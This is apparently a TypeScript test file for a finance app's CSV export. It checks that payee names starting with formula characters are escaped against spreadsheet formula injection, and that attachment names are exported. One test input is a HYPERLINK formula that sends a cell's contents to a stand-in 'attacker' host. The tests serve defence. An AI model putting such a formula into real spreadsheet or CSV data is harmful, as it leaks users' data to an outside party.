import { parse as csvParse } from 'csv-parse/sync';

import * as db from '#server/db';
import { q } from '#shared/query';

import { exportQueryToCSV, exportToCSV } from './export-to-csv';

describe('exportToCSV', () => {
  const accounts = [{ id: 'a1', name: 'Checking' }];
  const categoryGroups = [
    { name: 'Income', categories: [{ id: 'c1', name: 'Salary' }] },
  ];

  function makeTransaction(overrides: Record<string, unknown> = {}) {
    return {
      account: 'a1',
      date: '2026-01-01',
      payee: 'p1',
      notes: '',
      category: 'c1',
      amount: 10000,
      cleared: false,
      reconciled: false,
      ...overrides,
    };
  }

  async function payeeCell(payeeName: string, amount = 10000) {
    const csv = await exportToCSV(
      [makeTransaction({ amount })],
      accounts,
      categoryGroups,
      [{ id: 'p1', name: payeeName }],
    );
    const rows = csvParse(csv, { columns: true }) as Array<
      Record<string, string>
    >;
    return { row: rows[0], csv };
  }

  it.each([
    ['=HYPERLINK("http://attacker/?d="&B2,"x")'],
    ['=1+1'],
    ['+1+1'],
    ['-2+3'],
    ['@SUM(1+1)'],
    ['\tHELLO'],
    ['\rHELLO'],
  ])('prefixes a payee starting with %j with a single quote', async payload => {
    const { row } = await payeeCell(payload);
    expect(row.Payee).toBe("'" + payload);
  });

  it('does not prefix payees without a leading trigger character', async () => {
    const { row } = await payeeCell('Acme Corp');
    expect(row.Payee).toBe('Acme Corp');
  });

  it('does not prefix negative numeric amounts', async () => {
    const { row } = await payeeCell('Acme', -2500);
    expect(row.Amount).toBe('-25');
  });
});

describe('exportQueryToCSV attachments column', () => {
  beforeEach(async () => {
    await global.emptyDatabase()();
  });

  it('lists the attachment file names of each transaction', async () => {
    db.runQuery(
      "INSERT INTO accounts (id, name, offbudget, closed, sort_order) VALUES ('acct1', 'Checking', 0, 0, 1)",
    );
    db.runQuery(
      `INSERT INTO transactions (id, isParent, isChild, acct, amount, date, parent_id, sort_order, tombstone)
         VALUES ('plain', 0, 0, 'acct1', -1000, 20260101, NULL, 1, 0),
                ('none', 0, 0, 'acct1', -2000, 20260102, NULL, 2, 0),
                ('parent', 1, 0, 'acct1', -3000, 20260103, NULL, 3, 0),
                ('child', 0, 1, 'acct1', -3000, 20260103, 'parent', 4, 0)`,
    );
    const attach = (
      id: string,
      transactionId: string,
      name: string,
      tombstone = 0,
    ) =>
      db.runQuery(
        `INSERT INTO transaction_attachments
           (id, transaction_id, file_name, mime_type, size, storage, created_at, tombstone)
           VALUES (?, ?, ?, 'application/pdf', 1, 'local', ?, ?)`,
        [id, transactionId, name, id === 'a2' ? 2 : 1, tombstone],
      );
    attach('a1', 'plain', 'one.pdf');
    attach('a2', 'plain', 'two.pdf');
    attach('a3', 'parent', 'split.pdf');
    attach('a4', 'none', 'removed.pdf', 1);

    const csv = await exportQueryToCSV(q('transactions'));
    const rows = csvParse(csv, { columns: true }) as Array<
      Record<string, string>
    >;
    const byAmount = Object.fromEntries(
      rows.map(row => [row.Amount + '/' + row.Split_Amount, row.Attachments]),
    );

    expect(byAmount).toEqual({
      '-10/0': 'one.pdf; two.pdf',
      '-20/0': '',
      // The split's parent row carries its attachments; the child doesn't
      '0/-30': 'split.pdf',
      '-30/0': '',
    });
  });
});
